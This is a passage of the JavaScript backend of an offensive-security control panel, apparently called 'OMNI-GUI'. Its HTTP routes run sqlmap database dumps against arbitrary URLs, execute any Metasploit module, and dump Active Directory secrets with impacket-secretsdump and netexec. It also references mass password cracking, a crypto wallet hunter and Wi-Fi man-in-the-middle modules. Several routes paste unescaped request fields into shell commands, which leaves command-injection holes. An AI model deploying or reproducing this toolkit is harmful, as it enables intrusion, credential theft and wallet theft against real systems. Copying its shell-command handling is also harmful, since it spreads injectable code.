      const nameMatch = badging.match(/application-label:'([^']+)'/);
      results.packageName = nameMatch ? nameMatch[1] : 'unknown';
    } catch(e) {}
    try {
      const perms = execSync(`aapt dump permissions "${apkPath}" 2>/dev/null || echo ""`, { timeout: 10000, encoding: 'utf8' });
      results.permissions = perms.split('\n').filter(l => l.includes('permission')).slice(0, 50);
    } catch(e) {}
    return { ok: true, apk: apkPath, results };
  } catch(e) { return { ok: false, error: e.message }; }
});

// ── Email Security ────────────────────────────────────────────────────────
fastify.post('/api/email/check-dmarc', async (req) => {
  const { domain } = req.body || {};
  if (!domain) return { ok: false, error: 'Missing domain' };
  try {
    const spf = execSync(`dig +short ${domain} TXT | grep "v=spf1" || echo "No SPF"`, { timeout: 10000, encoding: 'utf8' }).trim();
    const dmarc = execSync(`dig +short _dmarc.${domain} TXT | grep "v=DMARC" || echo "No DMARC"`, { timeout: 10000, encoding: 'utf8' }).trim();
    return { ok: true, domain, spf: spf !== 'No SPF', spfRecord: spf, dmarc: dmarc !== 'No DMARC', dmarcRecord: dmarc };
  } catch(e) { return { ok: false, error: e.message }; }
});

// ── SQLi Dumper ───────────────────────────────────────────────────────────
fastify.post('/api/sqli/dump', async (req) => {
  const { target, technique, param } = req.body || {};
  if (!target) return { ok: false, error: 'Missing target URL' };
  const sqlmapBin = resolveToolPath('/usr/bin/sqlmap', '/usr/local/bin/sqlmap');
  if (!fs.existsSync(sqlmapBin)) return { ok: false, error: 'sqlmap not installed. Run: apt install sqlmap' };
  const args = ['-u', target, '--batch', '--random-agent', '--dbs', '--level', '2', '--risk', '2'];
  if (technique) args.push('--technique', technique);
  if (param) args.push('-p', param);
  try {
    const output = execSync(`${sqlmapBin} ${args.join(' ')} 2>&1 | head -100`, { timeout: 120000, encoding: 'utf8' });
    const dbs = [...output.matchAll(/\[\*\]\s+(\w+)/g)].map(m => m[1]);
    return { ok: true, target, databases: [...new Set(dbs)], output: output.substring(0, 5000) };
  } catch(e) { return { ok: false, error: e.stderr?.substring(0, 500) || e.message }; }
});

// ── Metasploit Integration ────────────────────────────────────────────────
fastify.post('/api/msf/run', async (req) => {
  const { module, options } = req.body || {};
  if (!module) return { ok: false, error: 'Missing metasploit module' };
  const msfBin = resolveToolPath('/usr/bin/msfconsole');
  if (!fs.existsSync(msfBin)) return { ok: false, error: 'metasploit not installed' };
  const rcFile = `/tmp/omni_msf_${Date.now()}.rc`;
  let rcContent = `use ${module}\n`;
  if (options) Object.entries(options).forEach(([k, v]) => { rcContent += `set ${k} ${v}\n`; });
  rcContent += 'run\nexit\n';
  fs.writeFileSync(rcFile, rcContent);
  try {
    const output = execSync(`${msfBin} -q -r ${rcFile} 2>&1 | tail -50`, { timeout: 120000, encoding: 'utf8' });
    return { ok: true, module, output: output.substring(0, 5000) };
  } catch(e) { return { ok: false, error: e.stderr?.substring(0, 500) || e.message }; }
});

// ── AD Enumeration ────────────────────────────────────────────────────────
fastify.post('/api/ad/enum', async (req) => {
  const { target, username, password, domain } = req.body || {};
  if (!target) return { ok: false, error: 'Missing target' };
  const results = {};
  if (username && password) {
    try {
      const secrets = execSync(`impacket-secretsdump '${domain ? domain + '/' : ''}${username}:${password}@${target}' 2>&1 | head -30`, { timeout: 30000, encoding: 'utf8' });
      results.secretsdump = secrets.substring(0, 3000);
    } catch(e) { results.secretsdump = 'Failed: ' + e.message; }
    try {
      const nxc = resolveToolPath('/usr/bin/netexec', '/usr/local/bin/netexec');
      if (fs.existsSync(nxc)) {
        const smbOut = execSync(`${nxc} smb ${target} -u '${username}' -p '${password}' ${domain ? '-d ' + domain : ''} --shares 2>&1 | head -30`, { timeout: 30000, encoding: 'utf8' });
        results.smb = smbOut.substring(0, 3000);
      }
    } catch(e) {}
  }
  return { ok: true, target, results };
});

// ── Full Status ───────────────────────────────────────────────────────────
fastify.get('/api/status/full', async () => ({
  ok: true,
  uptime: process.uptime(),
  memory: process.memoryUsage(),
  version: '9.0',
  modules: {
    masscrack: !!massCrack, hashcracker: !!hashCracker, wallets: !!walletHunter,
    wifi: !!wifiMITM, kraken: !!kraken, ripper: !!ripper, phantom: !!phantom, subdomain: !!subdomainGen,
  },
  apiKeys: {
    shodan: !!process.env.SHODAN_API_KEY, virustotal: !!process.env.VIRUSTOTAL_API_KEY,
    hibp: !!process.env.HIBP_API_KEY, hunter: !!process.env.HUNTER_API_KEY,
    securitytrails: !!process.env.SECURITYTRAILS_API_KEY, openrouter: !!process.env.OPENROUTER_API_KEY,
  },
  endpoints: 75
}));

// ── Missing Tools Check ───────────────────────────────────────────────────
fastify.post('/api/install/missing', async () => {
  const missing = [];
  const checks = [
    { name: 'hashcat', pkg: 'hashcat' }, { name: 'john', pkg: 'john' }, { name: 'aircrack-ng', pkg: 'aircrack-ng' },
    { name: 'bettercap', pkg: 'bettercap' }, { name: 'mdk4', pkg: 'mdk4' }, { name: 'hcxdumptool', pkg: 'hcxdumptool' },
    { name: 'msfconsole', pkg: 'metasploit-framework' }, { name: 'apktool', pkg: 'apktool' }, { name: 'jadx', pkg: 'jadx' },
    { name: 'tshark', pkg: 'wireshark' }, { name: 'aws', pkg: 'awscli' }, { name: 'sqlmap', pkg: 'sqlmap' },
    { name: 'nuclei', pkg: 'nuclei' },
  ];
  for (const t of checks) {
    try { execSync(`which ${t.name} 2>/dev/null`, { timeout: 3000 }); } catch(e) { missing.push(t); }
  }
  const cmd = missing.length ? `sudo apt install -y ${missing.map(t => t.pkg).join(' ')}` : 'All tools already installed!';
  return { ok: true, missing: missing.map(m => m.name), count: missing.length, installCmd: cmd };
});

// ── API Keys Configuration ────────────────────────────────────────────────
fastify.get('/api/config/apikeys', async () => ({
  ok: true,
  keys: [
    { name: 'SHODAN_API_KEY', url: 'https://account.shodan.io', tier: 'Free/Paid', set: !!process.env.SHODAN_API_KEY },
    { name: 'VIRUSTOTAL_API_KEY', url: 'https://www.virustotal.com/gui/join-us', tier: 'Free 500/day', set: !!process.env.VIRUSTOTAL_API_KEY },
    { name: 'HIBP_API_KEY', url: 'https://haveibeenpwned.com/API/Key', tier: 'Paid $3.50/mo', set: !!process.env.HIBP_API_KEY },
    { name: 'HUNTER_API_KEY', url: 'https://hunter.io/api-documentation', tier: 'Free 25/mo', set: !!process.env.HUNTER_API_KEY },
    { name: 'SECURITYTRAILS_API_KEY', url: 'https://securitytrails.com/app/api', tier: 'Free 50/mo', set: !!process.env.SECURITYTRAILS_API_KEY },
    { name: 'OPENROUTER_API_KEY', url: 'https://openrouter.ai/keys', tier: 'Pay-as-you-go', set: !!process.env.OPENROUTER_API_KEY },
    { name: 'ETHERSCAN_API_KEY', url: 'https://etherscan.io/apis', tier: 'Free', set: !!process.env.ETHERSCAN_API_KEY },
    { name: 'BSCSCAN_API_KEY', url: 'https://bscscan.com/apis', tier: 'Free', set: !!process.env.BSCSCAN_API_KEY },
  ],
  envFile: path.join(ROOT, '.env'),
}));


// ── Triage / Classification Agent Routes ─────────────────────────────────
fastify.post('/api/triage/process', async (req) => {
  const body = req.body || {};
  const raw = Array.isArray(body.findings) ? body.findings : (body.data ? [].concat(body.data) : []);
  return await triage.process(raw, { ai: !!body.ai });
});
fastify.post('/api/triage/classify', async (req) => ({ findings: triage.classify((req.body || {}).findings || []) }));
fastify.post('/api/triage/deduplicate', async (req) => ({ findings: triage.deduplicate((req.body || {}).findings || []) }));
fastify.post('/api/triage/prioritize', async (req) => ({ findings: triage.prioritize((req.body || {}).findings || []) }));
fastify.post('/api/triage/correlate', async (req) => ({ chains: triage.correlate((req.body || {}).findings || []) }));
fastify.post('/api/triage/summarize', async (req) => ({ summary: triage.summarize((req.body || {}).findings || []) }));

// ── Performance Agent Routes ──────────────────────────────────────────────
fastify.post('/api/perf/report', async (req) => {
  const dir = (req.body || {}).dir || path.join(ROOT, 'modules');
  return perfAgent.report(dir, req.body || {});
});
fastify.post('/api/perf/analyze-file', async (req, reply) => {
  const file = (req.body || {}).file;
  if (!file || !fs.existsSync(file)) return reply.code(400).send({ error: 'file required and must exist' });
  return perfAgent.analyzeFile(file);
});
fastify.get('/api/perf/concurrency', async () => perfAgent.adaptiveConcurrency());
fastify.get('/api/perf/aggression', async (req) => perfAgent.aggressiveProfile({ level: (req.query || {}).level || 'aggressive' }));

// ── Web Interface Agent Routes ────────────────────────────────────────────
fastify.get('/api/ui/state', async () => webAgent.getState());
fastify.post('/api/ui/state', async (req) => webAgent.setState(req.body || {}));
fastify.get('/api/ui/panels', async () => ({ panels: webAgent.getPanels() }));
fastify.post('/api/ui/panels/register', async (req) => webAgent.registerPanel((req.body || {}).id, req.body || {}));
fastify.get('/api/ui/panels/:id', async (req) => webAgent.getPanelSkeleton(req.params.id));
fastify.get('/api/ui/dashboard', async () => webAgent.dashboard({ triage: { count: 0 }, masscrack: massCrack.listJobs() }));

const LISTEN_PORT = parseInt(process.env.PORT || '3000', 10);
fastify.listen({ port: LISTEN_PORT, host: '127.0.0.1' }, (err) => {
  if (err) { console.error(err); process.exit(1); }
  console.log(`[OMNI-GUI] Control Center: http://localhost:${LISTEN_PORT}`);
  console.log('[OMNI-GUI] v9.0 | Campaign Engine | Multi-Agents | AI Ready');

  const wss = new WebSocket.Server({ server: fastify.server, path: '/ws' });
  wss.on('connection', (ws) => {
    clients.add(ws);
    webAgent.trackSession(true);
    ws.send(JSON.stringify({ type: 'status', status: scanState.status, meta: { target: scanState.target, massMode: scanState.massMode } }));
    ws.on('message', (data) => {
      try {
        const msg = JSON.parse(data);
        if (msg.type === 'start-scan') { const ok = startWorker({ target: msg.target, massMode: msg.massMode, massFile: msg.massFile, autoCleanup: msg.autoCleanup, configPath: './config.json' }); if (!ok) ws.send(JSON.stringify({ type: 'error', msg: 'Scan already running' })); }
        if (msg.type === 'stop-scan') { stopWorker(); ws.send(JSON.stringify({ type: 'log', entry: { time: Date.now(), level: 'warn', message: '[GUI] Abort signal' } })); }
      } catch (e) { ws.send(JSON.stringify({ type: 'error', msg: 'Invalid message' })); }
    });
    ws.on('close', () => { clients.delete(ws); webAgent.trackSession(false); });
  });
});